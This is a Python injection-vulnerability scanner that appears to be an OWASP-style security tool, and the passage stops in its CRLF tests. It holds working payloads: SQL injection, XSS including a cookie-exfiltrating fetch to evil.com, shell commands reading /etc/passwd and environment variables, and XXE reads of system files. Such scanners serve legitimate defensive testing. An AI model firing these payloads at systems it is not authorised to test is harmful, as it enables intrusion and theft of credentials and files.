"""
A05:2025 - Injection Scanner
============================
Performs exhaustive checks for all major injection vulnerability classes including:
- SQL Injection (Classic, Blind, Boolean-based, Time-based, UNION-based)
- Cross-Site Scripting (Reflected XSS via GET/POST parameters)
- OS Command Injection (; | && $() backticks)
- LDAP Injection
- XML External Entity (XXE) Injection
- NoSQL Injection
- HTTP Header Injection (CRLF)
- Path/Directory Traversal Injection
- Expression Language / Template Injection

Author: Principal Cybersecurity Expert
"""

import asyncio
import aiohttp
import re
from typing import List, Dict, Any


class A05InjectionScanner:
    """Detailed scanner for OWASP A05:2025 Injection."""

    def __init__(self, target: str):
        self.target = target.strip()
        # Normalize base URL: if only IP/domain is given, prepend http://
        if not self.target.startswith(('http://', 'https://')):
            self.base_url = f"http://{self.target}"
        else:
            self.base_url = self.target

    async def run_scan(self) -> Dict[str, Any]:
        """Execute all A05 sub-tests and aggregate findings."""
        findings = []

        # Run all detailed checks concurrently for speed + depth
        tasks = [
            self._check_sql_injection(),
            self._check_xss_reflected(),
            self._check_command_injection(),
            self._check_ldap_injection(),
            self._check_xxe_injection(),
            self._check_nosql_injection(),
            self._check_header_injection_crlf(),
            self._check_path_traversal_injection(),
            self._check_expression_language_injection()
        ]

        results = await asyncio.gather(*tasks, return_exceptions=True)

        # Flatten and collect all findings
        for res in results:
            if isinstance(res, list):
                findings.extend(res)
            elif isinstance(res, Exception):
                findings.append({
                    "title": "Scan Error",
                    "severity": "info",
                    "detail": f"An internal error occurred during scanning: {str(res)}",
                    "explanation": "The scanner encountered an unexpected condition while testing for injection vulnerabilities."
                })

        # Determine overall risk level based on findings
        risk_level = self._calculate_risk(findings)

        return {
            "category": "A05",
            "title": "Injection",
            "findings": findings,
            "summary": f"Completed A05 scan. Found {len(findings)} potential injection issue(s).",
            "risk_level": risk_level
        }

    # ────────────────────────────────────────────────
    #  Sub-Test 1: SQL Injection (SQLi)
    #  Tests classic, blind boolean-based, time-based, and UNION-based payloads
    # ────────────────────────────────────────────────
    async def _check_sql_injection(self) -> List[Dict]:
        findings = []

        # Common parameter names to test in query strings
        param_names = ["id", "user", "username", "name", "page", "search", "q", "query", "item", "product"]

        # SQLi payloads with expected behavioral indicators
        sqli_payloads = [
            {
                "payload": "'",
                "label": "Classic Single Quote Error-Based",
                "indicator_pattern": re.compile(
                    r"(syntax error|unexpected end of string|unclosed quotation|"
                    r"sql\s*message|you have an error in your sql|"
                    r"mysql_fetch|oracle.*error|sqlite3\.exceptions|"
                    r"pg_query\(\)|Warning: mysql|SQLSTATE)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "payload": "\"",
                "label": "Double Quote Error-Based",
                "indicator_pattern": re.compile(
                    r"(syntax error|unexpected end of string|unclosed quotation|"
                    r"sql\s*message|you have an error in your sql)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "payload": "' OR '1'='1",
                "label": "Boolean-Based Tautology (OR 1=1)",
                "indicator_pattern": None,  # Detected via response size comparison
                "is_boolean_test": True,
                "severity": "high"
            },
            {
                "payload": "' AND '1'='2",
                "label": "Boolean-Based Falsification (AND 1=2)",
                "indicator_pattern": None,  # Detected via response size comparison
                "is_boolean_test": True,
                "severity": "high"
            },
            {
                "payload": "' UNION SELECT NULL-- -",
                "label": "UNION-based NULL Probe",
                "indicator_pattern": re.compile(
                    r"(sql\s*message|mysql_fetch|oracle.*error|cannot use|"
                    r"total rows|column count)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "' UNION SELECT NULL,NULL-- -",
                "label": "UNION-based 2-Column Probe",
                "indicator_pattern": re.compile(
                    r"(sql\s*message|mysql_fetch|oracle.*error)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "' UNION SELECT NULL,NULL,NULL-- -",
                "label": "UNION-based 3-Column Probe",
                "indicator_pattern": re.compile(
                    r"(sql\s*message|mysql_fetch|oracle.*error)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "1; WAITFOR DELAY '0:0:5'--",
                "label": "Time-Based (SQL Server SLEEP)",
                "indicator_pattern": None,
                "is_time_test": True,
                "expected_delay_seconds": 4,
                "severity": "high"
            },
            {
                "payload": "1' AND SLEEP(5)--",
                "label": "Time-Based (MySQL/MariaDB SLEEP)",
                "indicator_pattern": None,
                "is_time_test": True,
                "expected_delay_seconds": 4,
                "severity": "high"
            },
            {
                "payload": "1 AND pg_sleep(5)--",
                "label": "Time-Based (PostgreSQL pg_sleep)",
                "indicator_pattern": None,
                "is_time_test": True,
                "expected_delay_seconds": 4,
                "severity": "high"
            },
            {
                "payload": "' AND (SELECT * FROM dual)='1",
                "label": "Oracle Database Fingerprint",
                "indicator_pattern": re.compile(
                    r"(oracle|ORA-\d+|invalid identifier)",
                    re.IGNORECASE
                ),
                "severity": "medium"
            },
            {
                "payload": "' AND (SELECT 1)=CAST((SELECT @@version) AS int)--",
                "label": "SQL Server Version Extraction Probe",
                "indicator_pattern": re.compile(
                    r"(microsoft|sql server|conversion failed)",
                    re.IGNORECASE
                ),
                "severity": "medium"
            }
        ]

        async with aiohttp.ClientSession() as session:
            # First, get a baseline response from the root URL for comparison
            try:
                baseline_resp = await session.get(
                    self.base_url,
                    timeout=aiohttp.ClientTimeout(total=10)
                )
                baseline_text = await baseline_resp.text()
                baseline_size = len(baseline_text)
                baseline_status = baseline_resp.status
            except Exception:
                baseline_text = ""
                baseline_size = 0
                baseline_status = 200

            for param in param_names:
                for payload_info in sqli_payloads:
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    indicator = payload_info.get("indicator_pattern")
                    is_boolean = payload_info.get("is_boolean_test", False)
                    is_time = payload_info.get("is_time_test", False)

                    test_url = f"{self.base_url}?{param}={payload_value}"

                    try:
                        start_time = asyncio.get_event_loop().time()
                        async with session.get(
                            test_url,
                            timeout=aiohttp.ClientTimeout(total=15)
                        ) as resp:
                            response_text = await resp.text()
                            end_time = asyncio.get_event_loop().time()
                            elapsed = end_time - start_time

                            # --- Error-Based Detection ---
                            if indicator and not is_boolean and not is_time:
                                if indicator.search(response_text):
                                    findings.append({
                                        "title": f"SQL Injection Detected ({label})",
                                        "severity": severity,
                                        "detail": (
                                            f"Parameter '{param}' with payload '{payload_value}' triggered a SQL-related "
                                            f"error response. The server returned status {resp.status} and the response body "
                                            f"matched known SQL error patterns."
                                        ),
                                        "explanation": (
                                            "You are vulnerable because user-supplied input is being concatenated directly into "
                                            "SQL queries without proper parameterization or escaping. An attacker can manipulate "
                                            "database queries to extract, modify, or delete data, bypass authentication, or even "
                                            "execute administrative operations on the database."
                                        )
                                    })

                            # --- Boolean-Based Blind Detection (response size comparison) ---
                            if is_boolean:
                                size_diff = abs(len(response_text) - baseline_size)
                                size_ratio = size_diff / max(baseline_size, 1)

                                # If response differs significantly from baseline (>30% change), likely vulnerable
                                if size_ratio > 0.30 or resp.status != baseline_status:
                                    findings.append({
                                        "title": f"Blind SQL Injection Detected ({label})",
                                        "severity": severity,
                                        "detail": (
                                            f"Parameter '{param}' with payload '{payload_value}' produced a response that differs "
                                            f"significantly from the baseline. Response size changed by {size_ratio:.0%} "
                                            f"(baseline: {baseline_size} bytes, test: {len(response_text)} bytes)."
                                        ),
                                        "explanation": (
                                            "You are vulnerable because the application's behavior changes based on boolean conditions "
                                            "injected into SQL queries. Even without visible error messages, an attacker can extract data "
                                            "character-by-character by observing differences in page content or HTTP status codes."
                                        )
                                    })

                            # --- Time-Based Blind Detection ---
                            if is_time:
                                expected_delay = payload_info.get("expected_delay_seconds", 3)
                                if elapsed >= expected_delay:
                                    findings.append({
                                        "title": f"Time-Based SQL Injection Detected ({label})",
                                        "severity": severity,
                                        "detail": (
                                            f"Parameter '{param}' with payload '{payload_value}' caused a response delay of "
                                            f"{elapsed:.1f} seconds (threshold: {expected_delay}s). This indicates the database "
                                            f"processed a time-delay function."
                                        ),
                                        "explanation": (
                                            "You are vulnerable because the application passes user input to SQL queries that support "
                                            "time-based functions. An attacker can extract data even from completely blind applications by "
                                            "measuring response times, confirming true/false conditions without any visible output changes."
                                        )
                                    })

                    except asyncio.TimeoutError:
                        # A timeout itself can indicate time-based SQLi if the payload includes a delay function
                        if is_time:
                            findings.append({
                                "title": f"Time-Based SQL Injection Detected ({label})",
                                "severity": severity,
                                "detail": (
                                    f"Parameter '{param}' with payload '{payload_value}' caused a request timeout, "
                                    f"strongly indicating the database executed a time-delay function."
                                ),
                                "explanation": (
                                    "You are vulnerable because the application passes user input to SQL queries that support "
                                    "time-based functions. The timeout confirms the server waited for a database sleep/delay command."
                                )
                            })
                    except Exception:
                        pass

        return findings

    # ────────────────────────────────────────────────
    #  Sub-Test 2: Cross-Site Scripting (Reflected XSS)
    #  Tests GET and POST parameters with diverse script payloads
    # ────────────────────────────────────────────────
    async def _check_xss_reflected(self) -> List[Dict]:
        findings = []

        param_names = ["id", "user", "username", "name", "page", "search", "q", "query", "msg", "message"]

        xss_payloads = [
            {
                "payload": "<script>alert('XSS')</script>",
                "label": "Classic Script Tag Injection",
                "detect_in_response": re.compile(r"<script>\s*alert\(['\"]XSS['\"]\)\s*</script>", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "<img src=x onerror=alert(1)>",
                "label": "Image Tag Event Handler Injection",
                "detect_in_response": re.compile(r"<img\s+src=x\s+onerror=alert\(1\)>", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "<svg onload=alert(1)>",
                "label": "SVG Onload Event Injection",
                "detect_in_response": re.compile(r"<svg\s+onload=alert\(1\)>", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "<body onload=alert(1)>",
                "label": "Body Onload Event Injection",
                "detect_in_response": re.compile(r"<body\s+onload=alert\(1\)>", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "<iframe src='javascript:alert(1)'>",
                "label": "Iframe JavaScript Protocol Injection",
                "detect_in_response": re.compile(r"<iframe\s+src=['\"]javascript:alert\(1\)['\"]>", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "\" onmouseover=\"alert(1)",
                "label": "Attribute Context OnMouseOver Injection",
                "detect_in_response": re.compile(r"onmouseover\s*=\s*[\"']alert\(1\)[\"']", re.IGNORECASE),
                "severity": "medium"
            },
            {
                "payload": "'><script>alert(document.cookie)</script>",
                "label": "Cookie-Accessing Script Injection",
                "detect_in_response": re.compile(r"<script>\s*alert\(document\.cookie\)\s*</script>", re.IGNORECASE),
                "severity": "critical"
            },
            {
                "payload": "<marquee onstart=alert(1)>",
                "label": "Marquee OnStart Event Injection (IE/Legacy)",
                "detect_in_response": re.compile(r"<marquee\s+onstart=alert\(1\)>", re.IGNORECASE),
                "severity": "medium"
            },
            {
                "payload": "<details open ontoggle=alert(1)>",
                "label": "Details Ontoggle Event Injection (HTML5)",
                "detect_in_response": re.compile(r"<details\s+open\s+ontoggle=alert\(1\)>", re.IGNORECASE),
                "severity": "medium"
            },
            {
                "payload": "<video><source onerror=alert(1)>",
                "label": "Video Source OnError Injection (HTML5)",
                "detect_in_response": re.compile(r"<video>\s*<source\s+onerror=alert\(1\)>", re.IGNORECASE),
                "severity": "medium"
            },
            {
                "payload": "javascript:alert(1)",
                "label": "JavaScript Protocol Context Injection",
                "detect_in_response": re.compile(r"javascript:\s*alert\(1\)", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "<script>fetch('https://evil.com/?c='+document.cookie)</script>",
                "label": "Cookie Exfiltration Script Injection",
                "detect_in_response": re.compile(r"<script>\s*fetch\(", re.IGNORECASE),
                "severity": "critical"
            },
            {
                "payload": "\"><script>alert(1)</script><input value=\"",
                "label": "HTML Comment / Input Tag Breaking Injection",
                "detect_in_response": re.compile(r"<script>\s*alert\(1\)\s*</script>", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "<input onfocus=alert(1) autofocus>",
                "label": "Input Autofocus OnFocus Injection",
                "detect_in_response": re.compile(r"<input\s+onfocus=alert\(1\)\s+autofocus>", re.IGNORECASE),
                "severity": "medium"
            }
        ]

        async with aiohttp.ClientSession() as session:
            for param in param_names:
                # ── GET Parameter Testing ──
                for payload_info in xss_payloads:
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    detector = payload_info["detect_in_response"]

                    test_url = f"{self.base_url}?{param}={payload_value}"

                    try:
                        async with session.get(
                            test_url,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            response_text = await resp.text()

                            if detector.search(response_text):
                                findings.append({
                                    "title": f"Reflected XSS Detected (GET - {label})",
                                    "severity": severity,
                                    "detail": (
                                        f"Parameter '{param}' via GET with payload '{payload_value}' was reflected "
                                        f"unencoded in the response body. The payload pattern was found intact, indicating "
                                        f"the input is rendered as executable HTML/JavaScript."
                                    ),
                                    "explanation": (
                                        "You are vulnerable because user-supplied input is embedded directly into HTML output "
                                        "without proper context-aware encoding. An attacker can inject malicious scripts that execute "
                                        "in the victim's browser session, enabling session hijacking, credential theft, defacement, "
                                        "or redirection to phishing pages."
                                    )
                                })

                    except Exception:
                        pass

                # ── POST Parameter Testing ──
                for payload_info in xss_payloads[:6]:  # Test top 6 payloads via POST for depth without excessive time
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    detector = payload_info["detect_in_response"]

                    post_data = aiohttp.FormData()
                    post_data.add_field(param, payload_value)

                    try:
                        async with session.post(
                            self.base_url,
                            data=post_data,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            response_text = await resp.text()

                            if detector.search(response_text):
                                findings.append({
                                    "title": f"Reflected XSS Detected (POST - {label})",
                                    "severity": severity,
                                    "detail": (
                                        f"Parameter '{param}' via POST with payload '{payload_value}' was reflected "
                                        f"unencoded in the response body. The injected script tag survived server-side processing."
                                    ),
                                    "explanation": (
                                        "You are vulnerable because POST form inputs are also rendered without proper encoding. "
                                        "XSS is not limited to URL parameters — any user-controlled input reflected in HTML output "
                                        "can be an attack vector, including form submissions, API calls, and AJAX requests."
                                    )
                                })

                    except Exception:
                        pass

        return findings

    # ────────────────────────────────────────────────
    #  Sub-Test 3: OS Command Injection
    #  Tests for shell metacharacters that break out of intended commands
    # ────────────────────────────────────────────────
    async def _check_command_injection(self) -> List[Dict]:
        findings = []

        param_names = ["id", "host", "ip", "domain", "file", "path", "cmd", "command", "server"]

        cmd_payloads = [
            {
                "payload": "; echo INJECTED_CMD",
                "label": "Semicolon Command Chaining",
                "detect_in_response": re.compile(r"INJECTED_CMD", re.IGNORECASE),
                "severity": "critical"
            },
            {
                "payload": "| echo INJECTED_PIPE",
                "label": "Pipe Command Chaining",
                "detect_in_response": re.compile(r"INJECTED_PIPE", re.IGNORECASE),
                "severity": "critical"
            },
            {
                "payload": "&& echo INJECTED_AND",
                "label": "AND Logical Operator Injection",
                "detect_in_response": re.compile(r"INJECTED_AND", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "|| echo INJECTED_OR",
                "label": "OR Logical Operator Injection",
                "detect_in_response": re.compile(r"INJECTED_OR", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "$(echo SUBSHELL_INJECTION)",
                "label": "Subshell Command Substitution $()",
                "detect_in_response": re.compile(r"SUBSHELL_INJECTION", re.IGNORECASE),
                "severity": "critical"
            },
            {
                "payload": "`echo BACKTICK_INJECTION`",
                "label": "Backtick Command Substitution",
                "detect_in_response": re.compile(r"BACKTICK_INJECTION", re.IGNORECASE),
                "severity": "critical"
            },
            {
                "payload": "; cat /etc/passwd",
                "label": "Sensitive File Read (/etc/passwd)",
                "detect_in_response": re.compile(
                    r"(root:x:0:|nobody:x:|daemon:x:)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "payload": "; whoami",
                "label": "Current User Identification (whoami)",
                "detect_in_response": re.compile(
                    r"(www-data|apache|nginx|root|system|daemon)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "; id",
                "label": "User/Group ID Enumeration (id)",
                "detect_in_response": re.compile(
                    r"(uid=\d+|gid=\d+)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "; uname -a",
                "label": "System Information Disclosure (uname -a)",
                "detect_in_response": re.compile(
                    r"(Linux|Darwin|Windows|FreeBSD|Kernel)",
                    re.IGNORECASE
                ),
                "severity": "medium"
            },
            {
                "payload": "; env",
                "label": "Environment Variable Enumeration (env)",
                "detect_in_response": re.compile(
                    r"(PATH=|HOME=|USER=|SHELL=)",
                    re.IGNORECASE
                ),
                "severity": "medium"
            },
            {
                "payload": "; ls -la /",
                "label": "Root Directory Listing (ls -la /)",
                "detect_in_response": re.compile(
                    r"(total \d+|drwxr-xr-x)",
                    re.IGNORECASE
                ),
                "severity": "medium"
            }
        ]

        async with aiohttp.ClientSession() as session:
            for param in param_names:
                for payload_info in cmd_payloads:
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    detector = payload_info["detect_in_response"]

                    test_url = f"{self.base_url}?{param}={payload_value}"

                    try:
                        async with session.get(
                            test_url,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            response_text = await resp.text()

                            if detector.search(response_text):
                                findings.append({
                                    "title": f"OS Command Injection Detected ({label})",
                                    "severity": severity,
                                    "detail": (
                                        f"Parameter '{param}' with payload '{payload_value}' produced output in the response "
                                        f"indicating that a system command was executed. The server returned status {resp.status}."
                                    ),
                                    "explanation": (
                                        "You are vulnerable because user-supplied input is concatenated directly into OS-level "
                                        "command strings without sanitization or allowlisting. An attacker can execute arbitrary "
                                        "system commands with the privileges of the web server process, potentially leading to full "
                                        "server compromise, data exfiltration, lateral movement, or remote code execution."
                                    )
                                })

                    except Exception:
                        pass

        return findings

    # ────────────────────────────────────────────────
    #  Sub-Test 4: LDAP Injection
    #  Tests for special LDAP characters that can break query syntax
    # ────────────────────────────────────────────────
    async def _check_ldap_injection(self) -> List[Dict]:
        findings = []

        param_names = ["user", "username", "uid", "login", "name", "search", "query"]

        ldap_payloads = [
            {
                "payload": ")(cn=)",
                "label": "LDAP Syntax Breaker - Closing Parentheses",
                "detect_indicator": "error_or_unexpected_content",
                "severity": "high"
            },
            {
                "payload": "*)(uid=*",
                "label": "LDAP Wildcard Injection",
                "detect_indicator": "expanded_results",
                "severity": "high"
            },
            {
                "payload": "admin)(cn=*))(|(cn=*",
                "label": "LDAP Authentication Bypass Pattern",
                "detect_indicator": "auth_bypass",
                "severity": "critical"
            },
            {
                "payload": "\\",
                "label": "LDAP Backslash Escape Character",
                "detect_indicator": "error_or_unexpected_content",
                "severity": "medium"
            },
            {
                "payload": "\"",
                "label": "LDAP Double Quote Injection",
                "detect_indicator": "error_or_unexpected_content",
                "severity": "medium"
            },
            {
                "payload": "/",
                "label": "LDAP Forward Slash (Distinguished Name Breaker)",
                "detect_indicator": "error_or_unexpected_content",
                "severity": "medium"
            }
        ]

        async with aiohttp.ClientSession() as session:
            # Get baseline for comparison
            try:
                baseline_resp = await session.get(
                    self.base_url,
                    timeout=aiohttp.ClientTimeout(total=10)
                )
                baseline_text = await baseline_resp.text()
                baseline_size = len(baseline_text)
            except Exception:
                baseline_text = ""
                baseline_size = 0

            for param in param_names:
                for payload_info in ldap_payloads:
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    indicator_type = payload_info["detect_indicator"]

                    test_url = f"{self.base_url}?{param}={payload_value}"

                    try:
                        async with session.get(
                            test_url,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            response_text = await resp.text()
                            response_size = len(response_text)

                            detected = False

                            if indicator_type == "error_or_unexpected_content":
                                # Look for LDAP-related error messages or significant behavioral changes
                                ldap_error_patterns = re.compile(
                                    r"(ldap.*error|invalid filter|syntax error|"
                                    r"bad search filter|unmatched parenthesis|"
                                    r"invalid dn|directory.*error|authentication failed)",
                                    re.IGNORECASE
                                )
                                if (ldap_error_patterns.search(response_text) or
                                        ldap_error_patterns.search(resp.headers.get("Content-Type", ""))):
                                    detected = True

                            elif indicator_type == "expanded_results":
                                # Wildcard injection should return more results than baseline
                                if response_size > baseline_size * 1.2:
                                    detected = True

                            elif indicator_type == "auth_bypass":
                                # Auth bypass patterns — look for logged-in indicators or status changes
                                auth_indicators = re.compile(
                                    r"(welcome|dashboard|logged in|session|authenticated|"
                                    r"user.*profile|account)",
                                    re.IGNORECASE
                                )
                                if (resp.status == 200 and
                                        auth_indicators.search(response_text) and
                                        response_size > baseline_size * 0.8):
                                    detected = True

                            if detected:
                                findings.append({
                                    "title": f"LDAP Injection Detected ({label})",
                                    "severity": severity,
                                    "detail": (
                                        f"Parameter '{param}' with payload '{payload_value}' triggered an LDAP-related anomaly. "
                                        f"The server responded with status {resp.status} and the response behavior suggests "
                                        f"the LDAP query syntax was affected by the injected characters."
                                    ),
                                    "explanation": (
                                        "You are vulnerable because user input is incorporated into LDAP queries without proper "
                                        "escaping of special LDAP metacharacters. An attacker can manipulate directory searches, "
                                        "bypass authentication filters, enumerate directory entries, or potentially access "
                                        "unauthorized attributes and objects within the directory service."
                                    )
                                })

                    except Exception:
                        pass

        return findings

    # ────────────────────────────────────────────────
    #  Sub-Test 5: XML External Entity (XXE) Injection
    #  Tests for XXE via POSTed XML bodies and URL parameters
    # ────────────────────────────────────────────────
    async def _check_xxe_injection(self) -> List[Dict]:
        findings = []

        xxe_payloads = [
            {
                "xml_body": (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    '<!DOCTYPE foo ['
                    '  <!ENTITY xxe SYSTEM "file:///etc/passwd">'
                    ']>'
                    '<root>&xxe;</root>'
                ),
                "label": "XXE - Local File Read (/etc/passwd)",
                "detect_in_response": re.compile(
                    r"(root:x:0:|nobody:x:|daemon:x:|bin:x:)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "xml_body": (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    '<!DOCTYPE foo ['
                    '  <!ENTITY xxe SYSTEM "file:///etc/hostname">'
                    ']>'
                    '<root>&xxe;</root>'
                ),
                "label": "XXE - Local File Read (/etc/hostname)",
                "detect_in_response": re.compile(
                    r"^[a-zA-Z0-9][a-zA-Z0-9.-]+$",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "xml_body": (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    '<!DOCTYPE foo ['
                    '  <!ENTITY xxe SYSTEM "file:///windows/win.ini">'
                    ']>'
                    '<root>&xxe;</root>'
                ),
                "label": "XXE - Local File Read (Windows win.ini)",
                "detect_in_response": re.compile(
                    r"(\[extensions\]|\[fonts\]|\.ini|windows)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "xml_body": (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    '<!DOCTYPE foo ['
                    '  <!ENTITY xxe SYSTEM "file:///proc/self/environ">'
                    ']>'
                    '<root>&xxe;</root>'
                ),
                "label": "XXE - Environment Variable Disclosure",
                "detect_in_response": re.compile(
                r"(PATH=|HOME=|USER=|LANG=|SHELL=)",
                re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "xml_body": (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    '<!DOCTYPE foo ['
                    '  <!ENTITY xxe SYSTEM "http://evil.com/xxe-test">'
                    ']>'
                    '<root>&xxe;</root>'
                ),
                "label": "XXE - SSRF / External Entity Fetch",
                "detect_in_response": re.compile(
                    r"(evil\.com|connection.*refused|network.*error|timeout)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "xml_body": (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    '<!DOCTYPE foo ['
                    '  <!ENTITY xxe SYSTEM "expect://id">'
                    ']>'
                    '<root>&xxe;</root>'
                ),
                "label": "XXE - Command Execution via expect://",
                "detect_in_response": re.compile(
                    r"(uid=\d+|gid=\d+|groups=)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            }
            ]

        async with aiohttp.ClientSession() as session:
            for payload_info in xxe_payloads:
                xml_body = payload_info["xml_body"]
                label = payload_info["label"]
                severity = payload_info["severity"]
                detector = payload_info["detect_in_response"]

                headers = {"Content-Type": "application/xml"}
                try:
                    async with session.post(
                        self.base_url,
                        data=xml_body.encode("utf-8"),
                        headers=headers,
                        timeout=aiohttp.ClientTimeout(total=10)
                    ) as resp:
                        response_text = await resp.text()
                        if detector.search(response_text):
                            findings.append({
                                "title": f"XXE Injection Detected ({label})",
                                "severity": severity,
                                "detail": (
                                    f"POSTed XML payload triggered an XXE condition. The server processed the "
                                    f"external entity reference and returned status {resp.status}. The response "
                                    f"body matched expected indicators for this attack vector."
                                ),
                                "explanation": (
                                    "You are vulnerable because the XML parser processes external entity declarations "
                                    "without restriction. An attacker can read local files, trigger server-side request "
                                    "forgery (SSRF), execute commands, or cause denial-of-service via billion-laughs "
                                    "entity expansion attacks."
                                )
                            })
                except Exception:
                    pass

            # Also test URL-based XML parameter injection
            xml_params = ["data", "xml", "body", "payload"]
            simple_xxe_payload = '<?xml version="1.0"?><!DOCTYPE x[<!ENTITY e SYSTEM "file:///etc/passwd">]><r>&e;</r>'
            for param in xml_params:
                test_url = f"{self.base_url}?{param}={simple_xxe_payload}"
                try:
                    async with session.get(
                        test_url,
                        timeout=aiohttp.ClientTimeout(total=10)
                    ) as resp:
                        response_text = await resp.text()
                        if re.search(r"(root:x:0:|nobody:x:|daemon:x:)", response_text, re.IGNORECASE):
                            findings.append({
                                "title": f"XXE Injection Detected (URL Parameter - {param})",
                                "severity": "critical",
                                "detail": (
                                    f"Parameter '{param}' accepted XML content and processed entity references, "
                                    f"exposing local file contents in the response."
                                ),
                                "explanation": (
                                    "You are vulnerable because user-supplied XML via URL parameters is parsed with "
                                    "external entity support enabled. This allows attackers to read arbitrary files "
                                    "from the server filesystem."
                                )
                            })
                except Exception:
                    pass

        return findings


    # ────────────────────────────────────────────────
    #  Sub-Test 6: NoSQL Injection (MongoDB-style)
    #  Tests for $ operators and prototype pollution vectors
    # ────────────────────────────────────────────────
    async def _check_nosql_injection(self) -> List[Dict]:
        findings = []
        param_names = ["id", "user", "username", "name", "query", "search", "filter", "q"]

        nosql_payloads = [
            {
                "payload": '{"$gt": ""}',
                "label": "MongoDB $gt (Greater Than) Operator",
                "severity": "high"
            },
            {
                "payload": '{"$ne": null}',
                "label": "MongoDB $ne (Not Equal) Operator",
                "severity": "high"
            },
            {
                "payload": '{"$gt": null}',
                "label": "MongoDB $gt Null Comparison",
                "severity": "high"
            },
            {
                "payload": "[$ne]",
                "label": "Prototype Pollution Bracket Notation",
                "severity": "medium"
            },
            {
                "payload": '{"$regex": ".*"}',
                "label": "MongoDB $regex ReDoS Vector",
                "severity": "high"
            },
            {
                "payload": "admin[$gt]",
                "label": "Bracket-Based NoSQL Query Injection",
                "severity": "medium"
            }
        ]

        async with aiohttp.ClientSession() as session:
            # Get baseline for comparison
            try:
                baseline_resp = await session.get(
                    self.base_url,
                    timeout=aiohttp.ClientTimeout(total=10)
                )
                baseline_text = await baseline_resp.text()
                baseline_size = len(baseline_text)
                baseline_status = baseline_resp.status
            except Exception:
                baseline_text = ""
                baseline_size = 0
                baseline_status = 200

            for param in param_names:
                for payload_info in nosql_payloads:
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    test_url = f"{self.base_url}?{param}={payload_value}"

                    try:
                        async with session.get(
                            test_url,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            response_text = await resp.text()
                            response_size = len(response_text)

                            # NoSQL injection often changes behavior (more results, auth bypass, etc.)
                            detected = False

                            # Check for significant behavioral change
                            if abs(response_size - baseline_size) / max(baseline_size, 1) > 0.25:
                                detected = True

                            # Check for error patterns indicating NoSQL query issues
                            nosql_errors = re.compile(
                                r"(mongo|nosql|query.*error|selector|operator|"
                                r"invalid.*expression|type.*error|cannot use)",
                                re.IGNORECASE
                            )
                            if nosql_errors.search(response_text):
                                detected = True

                            # Check for auth bypass indicators with $gt/$ne payloads
                            if "$gt" in payload_value or "$ne" in payload_value:
                                auth_indicators = re.compile(
                                    r"(welcome|dashboard|logged in|authenticated|"
                                    r"user.*profile|account|session)",
                                    re.IGNORECASE
                                )
                                if resp.status == 200 and auth_indicators.search(response_text):
                                    detected = True

                            if detected:
                                findings.append({
                                    "title": f"NoSQL Injection Detected ({label})",
                                    "severity": severity,
                                    "detail": (
                                        f"Parameter '{param}' with payload '{payload_value}' produced a response "
                                        f"differing from baseline by {abs(response_size - baseline_size)} bytes. "
                                        f"This suggests the NoSQL query was affected by operator injection."
                                    ),
                                    "explanation": (
                                        "You are vulnerable because user input is incorporated into NoSQL queries "
                                        "(e.g., MongoDB) without proper validation or type enforcement. An attacker "
                                        "can inject query operators to bypass authentication, extract data, or cause "
                                        "denial-of-service through regex-based attacks."
                                    )
                                })

                    except Exception:
                        pass

        return findings


    # ────────────────────────────────────────────────
    #  Sub-Test 7: HTTP Header / CRLF Injection
    #  Tests for %0D%0A sequences that can inject headers or split responses
    # ────────────────────────────────────────────────
    async def _check_header_injection_crlf(self) -> List[Dict]:
        findings = []
        param_names = ["id", "user", "redirect", "url", "next", "return", "lang", "language"]

        crlf_payloads = [
            {
                "payload": "%0D%0ASet-Cookie:%20test=injected",
                "label": "CRLF - Cookie Injection",
                "detect_in_response": re.compile(r"test\s*=\s*injected", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "%0D%0AContent-Type:%20text/plain",
                "label": "CRLF - Header Injection (Content-Type)",
                "detect_in_response": re.compile(r"text/plain", re.IGNORECASE),
                "severity": "high"
            },
            {
                "payload": "%0D%0AX-XSS-Protection:%200",
